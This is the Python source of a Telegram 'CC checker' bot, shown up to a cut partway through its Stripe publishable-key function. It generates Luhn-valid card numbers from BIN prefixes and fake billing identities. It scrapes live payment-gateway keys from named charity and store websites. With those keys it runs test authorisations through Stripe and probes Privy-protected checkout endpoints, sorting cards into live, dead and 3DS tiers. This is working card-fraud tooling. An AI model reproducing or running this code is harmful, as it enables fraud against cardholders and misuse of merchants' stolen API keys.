# cc_checker_bot.py — v5
# 3DS hardened + Privy session 3DS lookup + Chaos Auth GW + Shopify vault fix
import re
import os
import uuid
import random
import asyncio
import aiohttp
from io import BytesIO
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder, CommandHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters,
)

BOT_TOKEN = os.environ["BOT_TOKEN"]

# ─── Privy Config ─────────────────────────────────────────────────
PRIVY_APP_ID = os.environ.get("PRIVY_APP_ID", "cmdeg6ege004ul40msx6unipt")
PRIVY_BASE   = "https://auth.privy.io/api/v1"

# active Privy session token — set via /privy command or env
privy_token: str | None = os.environ.get("PRIVY_TOKEN", None)

NON_VBV_PREFIXES = [
    "400115","400563","400906","401053","401178","402361","403764","404588","405412","406123",
    "407158","408234","409312","410001","411090","412167","413245","414322","415401","416478",
    "417556","418634","419712","420789","421867","422945","424023","425101","426178","427256",
    "428334","429412","430489","431567","432645","433723","434801","435878","436956","438034",
    "439112","440189","441267","442345","443423","444501","445578","446656","447734","448812",
    "449889","450967","452045","453123","454201","455278","456356","457434","458512","459589",
    "460667","461745","462823","463901","464978","466056","467134","468212","469289","470367",
    "471445","472523","473601","474678","475756","476834","477912","478989","480067","481145",
    "482223","483301","484378","485456","486534","487612","488689","489767","490845","491923",
    "493001","494078","495156","496234","497312","498389","499467",
]

SCRAPE_TARGETS_DEFAULT = [
    "https://www.savethemanatee.org/donate/",
    "https://donate.wikimedia.org/",
    "https://www.khanacademy.org/donate",
    "https://www.doctorswithoutborders.org/donate",
    "https://www.aclu.org/donate",
    "https://www.eff.org/donate",
    "https://www.propublica.org/donate",
    "https://www.patreon.com/",
    "https://www.medium.com/",
]

SCRAPE_TARGETS_EXTRA = [
    "https://www.plannedparenthood.org/donate",
    "https://www.theatlantic.com/",
    "https://www.change.org/",
    "https://www.gofundme.com/",
    "https://www.kickstarter.com/",
    "https://www.indiegogo.com/",
    "https://store.steampowered.com/",
    "https://www.digitalocean.com/",
    "https://www.namecheap.com/",
    "https://www.squarespace.com/",
    "https://www.shopify.com/",
    "https://www.bigcartel.com/",
    "https://www.memberful.com/",
    "https://www.podia.com/",
    "https://www.teachable.com/",
]

SHOPIFY_STORES = [
    "https://allbirds.com",   "https://gymshark.com",
    "https://fashionnova.com","https://hauslabs.com",
    "https://chubbiesshorts.com","https://tentree.com",
    "https://mvmtbrand.com",  "https://puravidabracelets.com",
    "https://kirinstudio.com","https://velasseafoods.com",
]

GATEWAY_KEY_PATTERNS: dict[str, list[str]] = {
    "stripe_pk": [
        r'pk_live_[a-zA-Z0-9]{20,110}',
        r'publishableKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
        r'stripeKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
        r'NEXT_PUBLIC_STRIPE[_A-Z]*["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
    ],
    "stripe_sk": [
        r'sk_live_[a-zA-Z0-9]{20,110}',
        r'secretKey["\s:=]+["\']?(sk_live_[a-zA-Z0-9]{20,110})',
        r'STRIPE_SECRET[_A-Z]*["\s:=]+["\']?(sk_live_[a-zA-Z0-9]{20,110})',
        r'apiKey["\s:=]+["\']?(sk_live_[a-zA-Z0-9]{20,110})',
    ],
    "braintree": [
        r'[a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60}',
        r'tokenizationKey["\s:=]+["\']?([a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60})',
    ],
    "razorpay": [
        r'rzp_live_[a-zA-Z0-9]{14,30}',
        r'key_id["\s:=]+["\']?(rzp_live_[a-zA-Z0-9]{14,30})',
    ],
    "shopify_token": [
        r'["\']?X-Shopify-Storefront-Access-Token["\']?\s*[":,=]+\s*["\']?([a-f0-9]{32})',
        r'storefrontAccessToken["\s:=]+["\']?([a-f0-9]{32})',
        r'Shopify\.theme\.storefrontAccessToken\s*=\s*["\']([a-f0-9]{32})',
        r'(https?://[a-zA-Z0-9\-]+\.myshopify\.com)',
        r'myshopify_domain["\s:=]+["\']?([a-zA-Z0-9\-]+\.myshopify\.com)',
    ],
    # Chaos / Checkout.com
    "chaos_pk": [
        r'pk_[a-z]{3}_[a-zA-Z0-9]{40,80}',
        r'publicKey["\s:=]+["\']?(pk_[a-z]{3}_[a-zA-Z0-9]{40,80})',
        r'checkoutPublicKey["\s:=]+["\']?(pk_[a-z]{3}_[a-zA-Z0-9]{40,80})',
    ],
    "chaos_sk": [
        r'sk_[a-z]{3}_[a-zA-Z0-9]{40,80}',
        r'secretKey["\s:=]+["\']?(sk_[a-z]{3}_[a-zA-Z0-9]{40,80})',
        r'CHECKOUT_SECRET[_A-Z]*["\s:=]+["\']?(sk_[a-z]{3}_[a-zA-Z0-9]{40,80})',
    ],
}

cached_keys: dict[str, str] = {}
user_state:  dict[int, str] = {}

# ═══════════════════════════════════════════════════════════════════
# FAKE ADDRESS
# ═══════════════════════════════════════════════════════════════════
_ADDR_DB: dict[str, dict] = {
    "US": {
        "first": ["James","John","Robert","Michael","William","David","Richard",
                  "Mary","Patricia","Jennifer","Linda","Barbara","Susan","Jessica"],
        "last":  ["Smith","Johnson","Williams","Brown","Jones","Garcia","Miller",
                  "Davis","Wilson","Martinez","Anderson","Taylor","Thomas","Jackson"],
        "state_city": {
            "CA": (["Los Angeles","San Francisco","San Diego","Sacramento"], "9"),
            "TX": (["Houston","Dallas","Austin","San Antonio"],             "7"),
            "NY": (["New York City","Buffalo","Albany","Rochester"],        "1"),
            "FL": (["Miami","Orlando","Tampa","Jacksonville"],              "3"),
            "IL": (["Chicago","Aurora","Naperville","Rockford"],            "6"),
        },
        "streets": ["Main St","Oak Ave","Maple Dr","Cedar Ln","Elm St","Park Blvd"],
        "phone":   "+1-{a}{b}{c}-{d}{e}{f}-{g}{h}{i}{j}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(10000,99999)}"[:5],
    },
    "IN": {
        "first": ["Rahul","Priya","Amit","Sneha","Raj","Pooja","Vikram","Ananya"],
        "last":  ["Sharma","Patel","Singh","Kumar","Gupta","Shah","Verma","Joshi"],
        "state_city": {
            "MH": (["Mumbai","Pune","Nagpur"],    "4"),
            "DL": (["New Delhi","Dwarka"],        "11"),
            "KA": (["Bangalore","Mysore"],        "56"),
            "TN": (["Chennai","Coimbatore"],      "6"),
        },
        "streets": ["MG Road","Gandhi Nagar","Nehru Street","Station Road"],
        "phone":   "+91-{a}{b}{b}{c}{d}-{e}{f}{g}{h}{i}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(10000,99999)}"[:6],
    },
    "GB": {
        "first": ["Oliver","Jack","Harry","George","Noah","Olivia","Emma"],
        "last":  ["Smith","Jones","Williams","Taylor","Brown","Davies"],
        "state_city": {
            "ENG": (["London","Manchester","Birmingham"], "EC"),
            "SCT": (["Edinburgh","Glasgow"],             "EH"),
        },
        "streets": ["High Street","Church Lane","Victoria Road","King Street"],
        "phone":   "+44-7{a}{b}{c}-{d}{e}{f}-{g}{h}{i}",
        "zip_fn":  lambda prefix: (
            f"{prefix}{random.randint(1,9)} "
            f"{random.randint(1,9)}"
            f"{random.choice('ABCDEFGHJKLMNPQRSTUVWXYZ')}"
            f"{random.choice('ABCDEFGHJKLMNPQRSTUVWXYZ')}"
        ),
    },
    "CA": {
        "first": ["Liam","Emma","Noah","Olivia","William","Ava"],
        "last":  ["Smith","Brown","Tremblay","Martin","Roy","Wilson"],
        "state_city": {
            "ON": (["Toronto","Ottawa","Hamilton"], "M"),
            "BC": (["Vancouver","Victoria"],       "V"),
            "QC": (["Montreal","Quebec City"],     "H"),
        },
        "streets": ["Maple Ave","Oak Street","Queen Street","King Street"],
        "phone":   "+1-{a}{b}{c}-{d}{e}{f}-{g}{h}{i}{j}",
        "zip_fn":  lambda prefix: (
            f"{prefix}{random.randint(0,9)}{random.choice('ABCDEFGHIJKLMNOPQRSTUVWXYZ')} "
            f"{random.randint(0,9)}{random.choice('ABCDEFGHIJKLMNOPQRSTUVWXYZ')}{random.randint(0,9)}"
        ),
    },
}

_DEFAULT_ADDR = {
    "first":      ["Alex","Jordan","Morgan","Taylor","Casey"],
    "last":       ["Smith","Johnson","Williams","Brown","Jones"],
    "state_city": {"XX": (["Unknown City"], "00")},
    "streets":    ["Main Street","Central Ave"],
    "phone":      "+1-555-{a}{b}{c}-{d}{e}{f}{g}",
    "zip_fn":     lambda prefix: f"{random.randint(10000,99999)}",
}

def fake_address(country_code: str) -> dict:
    db    = _ADDR_DB.get(country_code.upper(), _DEFAULT_ADDR)
    state = random.choice(list(db["state_city"].keys()))
    cities, zip_prefix = db["state_city"][state]
    city    = random.choice(cities)
    house   = random.randint(1, 999)
    street  = random.choice(db["streets"])
    phone   = re.sub(r'\{[a-z]\}', lambda _: str(random.randint(0,9)), db["phone"])
    name    = f"{random.choice(db['first'])} {random.choice(db['last'])}"
    zipcode = db["zip_fn"](zip_prefix)
    return {
        "name":    name,
        "address": f"{house} {street}",
        "city":    city,
        "state":   state,
        "zip":     zipcode,
        "country": country_code.upper(),
        "phone":   phone,
    }

# ═══════════════════════════════════════════════════════════════════
# LUHN
# ═══════════════════════════════════════════════════════════════════
def luhn_check(card_number: str) -> bool:
    digits = [int(d) for d in card_number if d.isdigit()]
    if not (13 <= len(digits) <= 19):
        return False
    total = 0
    for i, d in enumerate(digits[::-1]):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0

def luhn_complete(partial: str) -> str:
    digits = [int(d) for d in partial] + [0]
    total  = 0
    for i, d in enumerate(digits[::-1]):
        if i == 0:
            continue
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    digits[-1] = (10 - (total % 10)) % 10
    return "".join(str(d) for d in digits)

def generate_cc(bin_prefix: str, length: int = 16) -> str:
    pad    = length - 1 - len(bin_prefix)
    middle = "".join(str(random.randint(0,9)) for _ in range(max(pad, 0)))
    return luhn_complete(bin_prefix + middle)

def random_expiry():
    return str(random.randint(1,12)).zfill(2), str(random.randint(26,30))

def random_cvv(amex: bool = False) -> str:
    return "".join(str(random.randint(0,9)) for _ in range(4 if amex else 3))

def generate_batch(bin_prefix: str, count: int = 1000) -> list[dict]:
    is_amex = bin_prefix.startswith("3")
    cards, seen, attempts = [], set(), 0
    while len(cards) < count and attempts < count * 5:
        attempts += 1
        cc = generate_cc(bin_prefix)
        if cc in seen:
            continue
        seen.add(cc)
        m, y = random_expiry()
        cards.append({"card": cc, "month": m, "year": y, "cvv": random_cvv(is_amex)})
    return cards

# ═══════════════════════════════════════════════════════════════════
# VBV / BIN
# ═══════════════════════════════════════════════════════════════════
def check_vbv(card: str, bin_data: dict) -> str:
    if card[:6] in NON_VBV_PREFIXES:
        return "non_vbv"
    if bin_data.get("prepaid"):
        return "non_vbv"
    if bin_data.get("type","").lower() == "debit" and \
       bin_data.get("scheme","").lower() in ["visa","mastercard"]:
        return "likely_non_vbv"
    if any(x in bin_data.get("brand","").lower() for x in ["corporate","business","purchasing"]):
        return "non_vbv"
    return "vbv"

def vbv_label(status: str) -> str:
    return {
        "non_vbv":        "🟢 Non-VBV",
        "likely_non_vbv": "🟡 Likely Non-VBV",
        "vbv":            "🔴 VBV / 3DS",
    }.get(status, "🔴 VBV / 3DS")

async def bin_lookup(bin_number: str) -> dict:
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                f"https://lookup.binlist.net/{bin_number[:8]}",
                headers={"Accept-Version": "3"},
                timeout=aiohttp.ClientTimeout(total=5),
            ) as r:
                if r.status == 200:
                    return await r.json()
    except Exception:
        pass
    return {}

def detect_brand(number: str) -> str:
    n = number.replace(" ","").replace("-","")
    for brand, pattern in {
        "Visa":        r"^4[0-9]{12}(?:[0-9]{3})?$",
        "Mastercard":  r"^5[1-5][0-9]{14}$|^2(2[2-9][1-9]|[3-6][0-9]{2}|7[01][0-9]|720)[0-9]{12}$",
        "Amex":        r"^3[47][0-9]{13}$",
        "Discover":    r"^6(?:011|5[0-9]{2})[0-9]{12}$",
        "JCB":         r"^(?:2131|1800|35\d{3})\d{11}$",
        "Diners Club": r"^3(?:0[0-5]|[68][0-9])[0-9]{11}$",
        "UnionPay":    r"^(62[0-9]{14,17})$",
    }.items():
        if re.match(pattern, n):
            return brand
    return "Unknown"

# ═══════════════════════════════════════════════════════════════════
# 3DS SIGNAL PARSER — HARDENED
# ═══════════════════════════════════════════════════════════════════
# Stripe next_action.type → human label
_3DS_ACTION_LABELS = {
    "use_stripe_sdk":    "3DS2 SDK",
    "redirect_to_url":   "3DS1 Redirect",
    "verify_with_microdeposits": "Microdeposit",
}

# Decline codes that mean issuer-level 3DS requirement
_3DS_DECLINE_CODES = {
    "authentication_required",
    "insufficient_funds_with_3ds",
    "card_not_supported_online",
    "online_or_offline_pin_required",
    "authentication_required_for_this_card",
}

def parse_stripe_3ds(pi_resp: dict) -> dict:
    """
    Full 3DS signal parser.
    Checks:
      - pi.status == requires_action / requires_source_action
      - pi.next_action.type (use_stripe_sdk = 3DS2, redirect_to_url = 3DS1)
      - pi.next_action.use_stripe_sdk.type (fingerprint / challenge / 3ds_method)
      - pi.last_payment_error.decline_code (issuer-level 3DS)
      - pi.payment_method_options.card.three_d_secure (Radar 3DS rules)
    Returns:
      {
        is_3ds:     bool
        ds_version: "3DS2" | "3DS1" | "issuer" | None
        flow:       "fingerprint" | "challenge" | "redirect" | "issuer" | None
        label:      str   (display text)
        acs_url:    str | None
        ds2_detail: dict | None  (from use_stripe_sdk sub-object)
        raw_action: dict | None
      }
    """
    status      = pi_resp.get("status","")
    next_action = pi_resp.get("next_action") or {}
    action_type = next_action.get("type","")
    last_err    = pi_resp.get("last_payment_error") or {}
    decline_code = last_err.get("decline_code","")
    err_code     = last_err.get("code","")

    result = {
        "is_3ds":     False,
        "ds_version": None,
        "flow":       None,
        "label":      "",
        "acs_url":    None,
        "ds2_detail": None,
        "raw_action": next_action or None,
    }

    # ── Path A: requires_action (Stripe-triggered 3DS) ─────────────
    if status in ("requires_action", "requires_source_action") and action_type:
        result["is_3ds"] = True

        if action_type == "use_stripe_sdk":
            # 3DS2 — most modern flow
            sdk = next_action.get("use_stripe_sdk", {})
            sdk_type = sdk.get("type","")               # three_d_secure_redirect | fingerprint | challenge
            stripe_js_method = sdk.get("stripe_js","")  # Stripe.js method hint
            result["ds_version"] = "3DS2"
            result["ds2_detail"] = sdk

            if "fingerprint" in sdk_type:
                result["flow"]  = "fingerprint"
                result["label"] = "🔵 3DS2 Fingerprint (silent)"
            elif "challenge" in sdk_type:
                result["flow"]  = "challenge"
                result["label"] = "🔵 3DS2 Challenge (OTP/biometric)"
            elif "three_d_secure_redirect" in sdk_type:
                result["flow"]  = "redirect"
                result["label"] = "🔵 3DS2 Redirect"
            else:
                result["flow"]  = sdk_type or "unknown"
                result["label"] = f"🔵 3DS2 ({sdk_type or 'unknown'})"

        elif action_type == "redirect_to_url":
            # 3DS1 — legacy, full browser redirect to ACS
            redir = next_action.get("redirect_to_url", {})
            result["ds_version"] = "3DS1"
            result["flow"]       = "redirect"
            result["acs_url"]    = redir.get("url","")
            result["label"]      = f"🔵 3DS1 ACS Redirect"

        else:
            result["ds_version"] = "unknown"
            result["flow"]       = action_type
            result["label"]      = f"🔵 3DS ({action_type})"

        return result

    # ── Path B: issuer declined with 3DS code ─────────────────────
    # This happens when issuer requires 3DS but the PI didn't trigger requires_action.
    # Common on non-Radar cards where decline_code signals 3DS at bank level.
    if decline_code in _3DS_DECLINE_CODES or err_code == "authentication_required":
        result["is_3ds"]     = True
        result["ds_version"] = "issuer"
        result["flow"]       = "issuer_decline"
        result["label"]      = f"🔵 Issuer 3DS ({decline_code or err_code})"
        return result

    # ── Path C: PaymentMethod.card.three_d_secure_usage ───────────
    # Available from PM response (pk-level tokenization)
    tds_usage = (pi_resp.get("card") or {}).get("three_d_secure_usage", {})
    if tds_usage.get("supported"):
        result["is_3ds"]     = True
        result["ds_version"] = "supported"
        result["flow"]       = "pm_flag"
        result["label"]      = "🔵 3DS Supported (PM flag)"
        return result

    # ── Path D: Stripe Radar 3DS rule triggered ───────────────────
    pmo_3ds = ((pi_resp.get("payment_method_options") or {})
               .get("card", {})
               .get("three_d_secure"))
    if pmo_3ds:
        result["is_3ds"]     = True
        result["ds_version"] = "radar"
        result["flow"]       = "radar_rule"
        result["label"]      = f"🔵 Radar 3DS Rule ({pmo_3ds})"
        return result

    return result  # is_3ds = False

def fmt_3ds(detail: dict | None) -> str:
    if not detail or not detail.get("is_3ds"):
        return "🟢 No 3DS"
    return detail.get("label", "🔵 3DS")

# ═══════════════════════════════════════════════════════════════════
# PRIVY SESSION — 3DS LOOKUP
# ═══════════════════════════════════════════════════════════════════
def _privy_headers(token: str | None = None) -> dict:
    h = {
        "privy-app-id": PRIVY_APP_ID,
        "Content-Type": "application/json",
        "Origin":       "https://app.privy.io",
        "Referer":      "https://app.privy.io/",
        "User-Agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0",
    }
    if token:
        h["Authorization"] = f"Bearer {token}"
    return h

async def privy_init_otp(session: aiohttp.ClientSession, email: str) -> dict:
    """Start Privy passwordless OTP flow."""
    async with session.post(
        f"{PRIVY_BASE}/passwordless/init",
        json={"email": email},
        headers=_privy_headers(),
        timeout=aiohttp.ClientTimeout(total=10),
    ) as r:
        return {"status": r.status, "body": await r.json()}

async def privy_verify_otp(
    session: aiohttp.ClientSession,
    email:   str,
    otp:     str,
) -> dict:
    """Complete Privy OTP → returns JWT session token."""
    async with session.post(
        f"{PRIVY_BASE}/passwordless/authenticate",
        json={"email": email, "code": otp},
        headers=_privy_headers(),
        timeout=aiohttp.ClientTimeout(total=10),
    ) as r:
        body  = await r.json()
        token = body.get("token")
        return {"status": r.status, "token": token, "user": body.get("user"), "raw": body}

async def privy_get_user(session: aiohttp.ClientSession, token: str) -> dict:
    """Verify Privy session + get linked accounts."""
    async with session.get(
        f"{PRIVY_BASE}/users/me",
        headers=_privy_headers(token),
        timeout=aiohttp.ClientTimeout(total=8),
    ) as r:
        return {"status": r.status, "body": await r.json()}

async def privy_3ds_lookup(
    session:  aiohttp.ClientSession,
    card:     dict,
    token:    str,
    app_base: str = "",
) -> dict:
    """
    Use Privy-authed session to call a Privy-protected payment endpoint.
    Flow:
      1. POST card to app's /api/payment endpoint (Privy JWT in Bearer)
      2. Parse 3DS signal from Stripe/Adyen/Checkout.com response body
      3. Return structured 3DS result

    app_base: root URL of the Privy-integrated app.
    If empty, tries common Privy app payment endpoint patterns.
    """
    headers = _privy_headers(token)

    # Endpoints to try (Privy-auth-protected payment/checkout paths)
    endpoints = [
        f"{app_base}/api/payment/create",
        f"{app_base}/api/v1/payment",
        f"{app_base}/api/checkout",
        f"{app_base}/api/v1/checkout",
        f"{app_base}/api/cards/charge",
        f"{app_base}/api/billing/charge",
    ] if app_base else []

    # Also try Privy's own embedded wallet payment flow
    # (some apps use Privy embedded wallets + server-side charge)
    privy_endpoints = [
        f"{PRIVY_BASE}/apps/{PRIVY_APP_ID}/payment",
        f"{PRIVY_BASE}/embedded-wallet/payment",
    ]

    card_payload = {
        "card_number":      card["card"],
        "exp_month":        int(card["month"]),
        "exp_year":         int("20" + card["year"]),
        "cvv":              card["cvv"],
        "amount":           100,
        "currency":         "usd",
        # Stripe-style fields some apps expect
        "card[number]":     card["card"],
        "card[exp_month]":  card["month"],
        "card[exp_year]":   "20" + card["year"],
        "card[cvc]":        card["cvv"],
    }

    for url in (endpoints + privy_endpoints):
        try:
            async with session.post(
                url, json=card_payload, headers=headers,
                timeout=aiohttp.ClientTimeout(total=10),
            ) as r:
                if r.status == 404:
                    continue
                try:
                    body = await r.json()
                except Exception:
                    body = {}

                # ── Stripe PI forwarded ───────────────────────────
                pi_status   = body.get("status","")
                next_action = body.get("next_action") or body.get("nextAction") or {}
                action_type = next_action.get("type","")

                if pi_status in ("requires_action","requires_source_action") or action_type:
                    detail = parse_stripe_3ds(body)
                    return {
                        "tier":       "REQUIRES_3DS",
                        "msg":        detail["label"],
                        "gateway":    f"Privy→{url.split('/api')[0].split('/')[-1]}",
                        "3ds_detail": detail,
                        "endpoint":   url,
                    }

                # ── Adyen forwarded ───────────────────────────────
                result_code = body.get("resultCode","")
                action      = body.get("action",{}) or {}
                if result_code in ("RedirectShopper","IdentifyShopper","ChallengeShopper") \
                   or action.get("type") in ("redirect","threeDS2Fingerprint","threeDS2Challenge"):
                    ver = "3DS2" if "Shopper" in result_code and result_code != "RedirectShopper" else "3DS1"
                    return {
                        "tier":       "REQUIRES_3DS",
                        "msg":        f"🔵 Adyen {result_code or action.get('type','')}",
                        "gateway":    f"Privy→Adyen",
                        "3ds_detail": {
                            "is_3ds":     True,
                            "ds_version": ver,
                            "flow":       action.get("type",""),
                            "label":      f"🔵 Adyen {result_code}",
                            "acs_url":    action.get("url",""),
                        },
                        "endpoint": url,
                    }

                # ── Checkout.com forwarded ────────────────────────
                links       = body.get("_links",{}) or {}
                cko_status  = body.get("status","")
                if "redirect" in links or cko_status == "Pending":
                    redirect_url = (links.get("redirect",{}) or {}).get("href","")
                    return {
                        "tier":       "REQUIRES_3DS",
                        "msg":        f"🔵 Checkout.com 3DS Redirect",
                        "gateway":    "Privy→Checkout.com",
                        "3ds_detail": {
                            "is_3ds":     True,
                            "ds_version": "3DS",
                            "flow":       "redirect",
                            "label":      "🔵 Checkout.com 3DS",
                            "acs_url":    redirect_url,
                        },
                        "endpoint": url,
                    }

                # ── Authorized / Live ─────────────────────────────
                if cko_status == "Authorized" or pi_status in ("requires_capture","succeeded"):
                    return {
                        "tier":       "CHARGED",
                        "msg":        f"Privy Auth ✅",
                        "gateway":    "Privy",
                        "3ds_detail": None,
                        "endpoint":   url,
                    }

        except asyncio.TimeoutError:
            continue
        except Exception:
            continue

    return {
        "tier":       "UNKNOWN",
        "msg":        "No Privy payment endpoint found",
        "gateway":    "Privy",
        "3ds_detail": None,
        "endpoint":   None,
    }

# ═══════════════════════════════════════════════════════════════════
# SCRAPE GATEWAY KEYS
# ═══════════════════════════════════════════════════════════════════
async def scrape_one_all(session: aiohttp.ClientSession, url: str) -> dict[str, str]:
    found: dict[str, str] = {}
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
            "Accept":     "text/html,application/xhtml+xml,*/*;q=0.8",
        }
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=10)) as r:
            if r.status != 200:
                return found
            text = await r.text()
            for gw, patterns in GATEWAY_KEY_PATTERNS.items():
                if gw in found:
                    continue
                for pat in patterns:
                    m = re.search(pat, text)
                    if m:
                        key = (m.group(1) if m.lastindex else m.group(0)).strip("\"' ")
                        prefix_map = {
                            "stripe_pk":     "pk_live_",
                            "stripe_sk":     "sk_live_",
                            "braintree":     "_production_",
                            "razorpay":      "rzp_live_",
                            "shopify_token": "",
                            "chaos_pk":      "pk_",
                            "chaos_sk":      "sk_",
                        }
                        prefix = prefix_map.get(gw, "")
                        if prefix in key or prefix == "":
                            found[gw] = key
                            break
    except Exception:
        pass
    return found

async def scrape_all_gateways(targets: list[str], progress_msg=None) -> dict:
    keys:     dict[str, str] = {}
    found_at: dict[str, str] = {}
    tried = 0
    async with aiohttp.ClientSession() as session:
        for url in targets:
            tried += 1
            if len(keys) >= len(GATEWAY_KEY_PATTERNS):
                break
            if progress_msg:
                try:
                    await progress_msg.edit_text(
                        f"🔑 *Gateway keys dhundh raha hun...*\n\n"
                        f"Sites tried: `{tried}/{len(targets)}`\n"
                        f"Current: `{url[:45]}`\n"
                        f"Found: `{', '.join(keys.keys()) or 'none'}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass
            batch = await scrape_one_all(session, url)
            for gw, key in batch.items():
                if gw not in keys:
                    keys[gw]     = key
                    found_at[gw] = url
    for gw, key in keys.items():
        cached_keys[gw] = key
    return {"keys": keys, "tried": tried, "found_at": found_at}

# ═══════════════════════════════════════════════════════════════════
# TIER SYSTEM
# ═══════════════════════════════════════════════════════════════════
TIER_ICONS = {
    "CHARGED":      "💚",
    "LIVE":         "✅",
    "REQUIRES_3DS": "🔵",
    "DEAD":         "❌",
    "UNKNOWN":      "⚠️",
    "NO_KEY":       "🔑",
}

TIER_RANK = {"CHARGED":5,"LIVE":4,"REQUIRES_3DS":3,"UNKNOWN":2,"DEAD":1,"NO_KEY":0}

STRIPE_LIVE_CODES = {
    "card_declined","insufficient_funds","do_not_honor",
    "transaction_not_allowed","card_not_supported",
    "currency_not_supported","duplicate_transaction",
    "processing_error","call_issuer","pick_up_card",
    "generic_decline","service_not_allowed",
}
STRIPE_DEAD_CODES = {
    "incorrect_number","invalid_number","invalid_expiry_month",
    "invalid_expiry_year","invalid_cvc","expired_card",
    "lost_card","stolen_card","card_velocity_exceeded",
    "incorrect_cvc","incorrect_zip","incorrect_address",
}
STRIPE_3DS_DECLINE_CODES = {
    "authentication_required",
    "insufficient_funds_with_3ds",
    "card_not_supported_online",
    "online_or_offline_pin_required",
}

# ═══════════════════════════════════════════════════════════════════
# STRIPE SK — AUTH/CHARGE (HARDENED 3DS)
# ═══════════════════════════════════════════════════════════════════
async def gw_stripe_sk(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("stripe_sk")
    if not key:
        return {"tier":"NO_KEY","msg":"No SK Key","gateway":"Stripe SK","3ds_detail":None}

    headers = {
        "Authorization": f"Bearer {key}",
        "Content-Type":  "application/x-www-form-urlencoded",
    }

    # Step 1 — PaymentMethod
    pm_data = {
        "type":            "card",
        "card[number]":    card["card"],
        "card[exp_month]": card["month"],
        "card[exp_year]":  "20" + card["year"],
        "card[cvc]":       card["cvv"],
    }
    try:
        async with session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=pm_data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            pm = await r.json()
            if r.status != 200 or not pm.get("id"):
                err  = pm.get("error",{})
                code = err.get("code","")
                msg  = err.get("message","unknown")[:60]
                return {"tier":"DEAD" if code in STRIPE_DEAD_CODES else "UNKNOWN",
                        "msg":msg,"gateway":"Stripe SK","3ds_detail":None}
            pm_id = pm["id"]

        # Step 2 — PaymentIntent
        # request_three_d_secure=any forces Radar to flag 3DS-eligible cards
        pi_data = {
            "amount":           "100",
            "currency":         "usd",
            "payment_method":   pm_id,
            "confirm":          "true",
            "capture_method":   "manual",
            "return_url":       "https://example.com",
            "payment_method_options[card][request_three_d_secure]": "any",
        }
        async with session.post(
            "https://api.stripe.com/v1/payment_intents",
            data=pi_data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=15),
        ) as r:
            pi = await r.json()
            status = pi.get("status","")

            # Auth passed
            if status == "requires_capture":
                pi_id = pi.get("id","")
                if pi_id:
                    try:
                        await session.post(
                            f"https://api.stripe.com/v1/payment_intents/{pi_id}/cancel",
                            headers=headers, timeout=aiohttp.ClientTimeout(total=5),
                        )
                    except Exception:
                        pass
                return {"tier":"CHARGED","msg":"$1 Auth ✅ (manual capture)","gateway":"Stripe SK","3ds_detail":None}

            if status == "succeeded":
                return {"tier":"CHARGED","msg":"Charged $1 ✅","gateway":"Stripe SK","3ds_detail":None}

            # 3DS parse — full hardened parser
            detail = parse_stripe_3ds(pi)
            if detail["is_3ds"]:
                label = detail["label"]
                acs   = f" | ACS: {detail['acs_url'][:35]}..." if detail.get("acs_url") else ""
                return {
                    "tier":       "REQUIRES_3DS",
                    "msg":        f"{label}{acs}",
                    "gateway":    "Stripe SK",
                    "3ds_detail": detail,
                }

            # Declined
            last_err     = pi.get("last_payment_error") or pi.get("error") or {}
            code         = last_err.get("code","")
            decline_code = last_err.get("decline_code","")
            msg          = last_err.get("message","unknown")[:60]

            if decline_code in STRIPE_3DS_DECLINE_CODES:
                d = {"is_3ds":True,"ds_version":"issuer","flow":"issuer_decline",
                     "label":f"🔵 Issuer 3DS ({decline_code})","acs_url":None,"ds2_detail":None,"raw_action":None}
                return {"tier":"REQUIRES_3DS","msg":d["label"],"gateway":"Stripe SK","3ds_detail":d}

            if code in STRIPE_LIVE_CODES or decline_code in STRIPE_LIVE_CODES:
                return {"tier":"LIVE","msg":msg,"gateway":"Stripe SK","3ds_detail":None}
            if code in STRIPE_DEAD_CODES:
                return {"tier":"DEAD","msg":msg,"gateway":"Stripe SK","3ds_detail":None}

            return {"tier":"UNKNOWN","msg":f"status={status} {msg}","gateway":"Stripe SK","3ds_detail":None}

    except asyncio.TimeoutError:
        return {"tier":"UNKNOWN","msg":"Timeout","gateway":"Stripe SK","3ds_detail":None}
    except Exception as e:
        return {"tier":"UNKNOWN","msg":str(e)[:40],"gateway":"Stripe SK","3ds_detail":None}

# ═══════════════════════════════════════════════════════════════════
# STRIPE PK — TOKENIZE + 3DS FLAG
# ═══════════════════════════════════════════════════════════════════
async def gw_stripe_pk(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("stripe_pk")
    if not key:
        return {"tier":"NO_KEY","msg":"No PK Key","gateway":"Stripe PK","3ds_detail":None}

    headers = {
        "Authorization": f"Bearer {key}",
        "Content-Type":  "application/x-www-form-urlencoded",
    }
    pm_data = {
        "type":              "card",
        "card[number]":      card["card"],
        "card[exp_month]":   card["month"],
        "card[exp_year]":    "20" + card["year"],
        "card[cvc]":         card["cvv"],
        "billing_details[name]": "John Doe",
    }
    try:
        async with session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=pm_data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if r.status == 200 and resp.get("id"):
